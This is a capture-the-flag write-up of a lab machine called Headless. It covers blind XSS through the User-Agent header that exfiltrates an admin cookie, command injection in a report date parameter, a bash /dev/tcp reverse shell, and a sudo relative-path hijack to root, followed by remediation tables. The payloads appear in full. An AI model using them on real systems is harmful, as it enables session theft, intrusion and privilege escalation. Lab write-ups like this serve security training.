<img src="Images/Headless%20-%20logo.png" width="240">

# Table of Contents

- [Recon](#recon)
    - [Nmap](#nmap)
    - [Web](#web)
    - [Directory Brute Force](#directory-brute-force)
    - [Contact Form](#contact-form)
    - [Blind XSS](#blind-xss)
- [Foothold](#foothold)
    - [Command Injection](#command-injection)
    - [Shell as dvir](#shell-as-dvir)
- [Privilege Escalation](#privilege-escalation)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

# Attack Chain

```
└─► nmap -sVC → OpenSSH 9.2 (22), Werkzeug 2.2.2 / Python 3.11 (5000)
 └─► ffuf directory brute force → /support, /dashboard (500)
  └─► is_admin cookie decoded to "user" → authorization trusted client-side
   └─► reflected payload in message field → blocked by request filter
    └─► blind XSS in User-Agent header → admin cookie exfiltrated to listener
     └─► forged is_admin="admin" cookie → /dashboard access
      └─► command injection in date parameter (Generate Report) → shell as dvir
       └─► sudo -l → NOPASSWD on /usr/bin/syscheck
        └─► relative-path ./initdb.sh hijack → SUID /tmp/rootbash → root
```

# Recon

## Nmap

A service and default-script scan was run against the target.

```
nmap -sVC 10.129.*.* -oA scans/bounty
Starting Nmap 7.93 ( https://nmap.org ) at 2027-01-01 19:13 CET
Nmap scan report for 10.129.*.*
Host is up (0.13s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 900294283dab2274df0ea3b20f2bc617 (ECDSA)
|_  256 2eb90824021b609460b384a99e1a60ca (ED25519)
5000/tcp open  upnp?
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     Server: Werkzeug/2.2.2 Python/3.11.2
|     Date: Fri, 01 Jan 2027 18:15:16 GMT
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 2799
|     Set-Cookie: is_admin=InVzZXIi.uAlmXlTvm8vyihjNaPDWnvB_Zfs; Path=/
|     Connection: close
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <title>Under Construction</title>
```

Two services were exposed: OpenSSH on port 22 and a Werkzeug development server (Python 3.11 / Flask) on port 5000. The initial response already set an interesting cookie, `is_admin=InVzZXIi...`, signed with the itsdangerous `value.signature` format. The value part `InVzZXIi` is urlsafe base64 and decoded to the JSON string `"user"`.

## Web

Port 5000 served an "Under Construction" landing page.

![Web Default](Images/Headless%20-%20web%20default.png)

## Directory Brute Force

A directory brute force was run with `ffuf`, which revealed `support` and `dashboard`.

```
ffuf -c -w /opt/lists/seclists/Discovery/Web-Content/raft-large-directories.txt -u "http://10.129.*.*:5000/FUZZ"

support                 [Status: 200, Size: 2363, Words: 836, Lines: 93, Duration: 65ms]
dashboard               [Status: 500, Size: 265, Words: 33, Lines: 6, Duration: 45ms]
```

`/support` returned a normal page, while `/dashboard` returned a 500 error, suggesting an authenticated area that broke when reached without the right privileges.

## Contact Form

Following the **For questions** link redirected to a support contact form.

![Contact Form](Images/Headless%20-%20contact%20form.png)

Inspecting the cookies confirmed the `is_admin` value was set to `"user"`, and the `HttpOnly` flag was set to false. Because the cookie was therefore readable from JavaScript via `document.cookie`, and the form stated that submissions were forwarded to an administrator for review, a client-side authorization flag plus an admin who views our input was the right setup for stealing an admin session through XSS.

![Cookie Settings](Images/Headless%20-%20cookie%20settings.png)

## Blind XSS

A first test payload was submitted in the message field.

```
<img src=x onerror='fetch("http://10.10.*.*/msg")' />
```

The request was rejected by an input filter that flagged the submission as a hacking attempt.

![Hacking Attempt](Images/Headless%20-%20hacking%20attempt.png)

URL-encoding the payload was accepted by the filter, but no callback ever reached the listener, so the message body was either stripped or not rendered in the admin's view.

Since the submission response confirmed the request was forwarded to an admin for investigation, the request was replayed in Burp with the payload moved into a request header instead of the body. The `User-Agent` header was not sanitized the way the form field was.

```
POST /support HTTP/1.1
Host: 10.129.*.*:5000
User-Agent: <img src=x onerror='fetch("http://10.10.*.*/header")' />
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 117
Origin: http://10.129.*.*:5000
Connection: keep-alive
Referer: http://10.129.*.*:5000/support
Cookie: is_admin=InVzZXIi.uAlmXlTvm8vyihjNaPDWnvB_Zfs
Upgrade-Insecure-Requests: 1
Priority: u=0, i

fname=test&lname=test&email=a%40a.com&phone=1&message=<img+src%3dx+onerror%3d'fetch("http%3a//10.10.*.*/xss")'+/>
```

The listener received a hit on `/header`, confirming a blind XSS that fired inside the admin's browser when the header was rendered.

```
python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.*.* - - [01/Jan/2027 19:24:42] code 404, message File not found
10.129.*.* - - [01/Jan/2027 19:24:42] "GET /header HTTP/1.1" 404 -
```

The payload was then changed to exfiltrate the admin's cookie.

```
<img src=x onerror='fetch("http://10.10.*.*/?c=" + document.cookie)' />
```

After resubmitting and waiting for the admin to review the ticket, the admin cookie landed on the listener.

```
10.129.*.* - - [01/Jan/2027 19:28:49] "GET /?c=is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0 HTTP/1.1" 200 -
```

The stolen value `ImFkbWluIg` base64-decoded to `"admin"`. Replacing the local `is_admin` cookie with this value granted access to `/dashboard`.

![Dashboard](Images/Headless%20-%20dashboard.png)

# Foothold

## Command Injection

Clicking **Generate Report** on the dashboard issued the following request, carrying a single `date` parameter.

```
POST /dashboard HTTP/1.1
Host: 10.129.*.*:5000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 18
Origin: http://10.129.*.*:5000
Connection: keep-alive
Referer: http://10.129.*.*:5000/dashboard
Cookie: is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0
Upgrade-Insecure-Requests: 1
Priority: u=0, i

date=2023-09-15
```

The value looked like it was passed straight to a shell, so a command separator was appended to test for command injection.

```
date=2023-09-15;id
```

The response embedded the output of `id` in the report, confirming arbitrary command execution as the `dvir` user.

```
HTTP/1.1 200 OK
Server: Werkzeug/2.2.2 Python/3.11.2
Date: Fri, 01 Jan 2027 18:32:56 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 2087
Connection: close

<SNIP>

    <div id="output-container">
    <div id="output-content" style="background-color: green; color: white; padding: 10px; border-radius: 5px;">
        Systems are up and running!
uid=1000(dvir) gid=1000(dvir) groups=1000(dvir),100(users)

<SNIP>
```

## Shell as dvir

The injection was turned into a reverse shell by chaining a bash TCP payload onto the `date` parameter and sending it through Burp.

```
date=2023-09-15;bash+-c+'bash+-i+>%26+/dev/tcp/10.10.*.*/6767+0>%261'
```

A listener caught the connection as `dvir`.

```
penelope -p 6767

dvir@headless:~/app$
```

The user flag was obtained from here.

# Privilege Escalation

The `dvir` user's sudo rights were enumerated.

```
dvir@headless:~$ sudo -l
Matching Defaults entries for dvir on headless:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User dvir may run the following commands on headless:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

`/usr/bin/syscheck` could be run as root without a password and the script was readable.

```
#!/bin/bash

if [ "$EUID" -ne 0 ]; then
  exit 1
fi

last_modified_time=$(/usr/bin/find /boot -name 'vmlinuz*' -exec stat -c %Y {} + | /usr/bin/sort -n | /usr/bin/tail -n 1)
formatted_time=$(/usr/bin/date -d "@$last_modified_time" +"%d/%m/%Y %H:%M")
/usr/bin/echo "Last Kernel Modification Time: $formatted_time"

disk_space=$(/usr/bin/df -h / | /usr/bin/awk 'NR==2 {print $4}')
/usr/bin/echo "Available disk space: $disk_space"

load_average=$(/usr/bin/uptime | /usr/bin/awk -F'load average:' '{print $2}')
/usr/bin/echo "System load average: $load_average"

if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
else
  /usr/bin/echo "Database service is running."
fi

exit 0
```

Every binary in the script was called by absolute path, which blocked PATH hijacking. The exception was the last step: `./initdb.sh` was called by a relative path. When the script runs, `.` resolves to the caller's current working directory, not the directory where `syscheck` lives. Because the script runs as root and that branch only requires that no process named exactly `initdb.sh` is already running (nearly always the case), a malicious `initdb.sh` placed in the working directory would be executed as root.

A payload `initdb.sh` was created in the home directory to drop a SUID copy of bash.

```
#!/bin/bash

cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
```

It was made executable.

```
dvir@headless:~$ chmod +x initdb.sh
```

Then `syscheck` was launched with sudo from the same directory.

```
dvir@headless:~$ sudo /usr/bin/syscheck
```

The SUID bash was created.

```
dvir@headless:~$ ls /tmp
rootbash
```

Running it with `-p` preserved the effective UID of root.

```
rootbash-5.2# id
uid=1000(dvir) gid=1000(dvir) euid=0(root) groups=1000(dvir),100(users)
```

And the root flag was obtained.

> [!TIP]
> **Machine rooted**

# Findings

| Finding                                                                  | Severity | Impact                                                                 | Remediation                                                                                   |
| ------------------------------------------------------------------------ | -------- | ---------------------------------------------------------------------- | --------------------------------------------------------------------------------------------- |
| OS command injection in the report `date` parameter                      | High     | Arbitrary command execution as `dvir`, leading to an interactive shell | Never pass user input to a shell; use parameterised/library calls and strict input validation |
| Sudo script executing a relative-path `./initdb.sh` as root              | High     | Local privilege escalation from `dvir` to root                         | Call the script by absolute path from a non-writable directory; restrict the sudo grant       |
| Blind XSS via unsanitized `User-Agent` header rendered in the admin view | High     | Theft of the admin session cookie and full app takeover                | Sanitize and output-encode all user-controlled input, request headers included                |
| Authorization based on a client-controlled `is_admin` cookie             | Medium   | Horizontal/vertical privilege escalation within the application        | Enforce authorization server-side; never trust client-supplied role flags                     |

# Remediation

|Vulnerability|Recommendation|
|---|---|
|Command injection|Replace shell execution with a safe language API; if a command is unavoidable, pass arguments as an array without a shell and validate the `date` value against a strict format (e.g. `YYYY-MM-DD`)|
|Relative-path sudo script|Reference `/usr/bin/initdb.sh` (or an equivalent fixed, root-owned path) and have the script `cd` into a non-writable directory before execution; scope the `NOPASSWD` entry as tightly as possible|
|Blind XSS|Apply consistent input sanitization and context-aware output encoding across every sink, including headers; add a restrictive Content-Security-Policy|
|Client-side `is_admin` cookie|Derive the admin role from a server-side session store rather than a signed client value; rotate the signing secret|

# Cleanup

| Artifact                 | Location               | Action |
| ------------------------ | ---------------------- | ------ |
| SUID bash copy           | `/tmp/rootbash`        | Remove |
| Malicious payload script | `/home/dvir/initdb.sh` | Remove |


<div align="center">
  <img src="Images/Headless%20-%20pwned.png" width="600" alt="Headless has been Pwned">
</div>
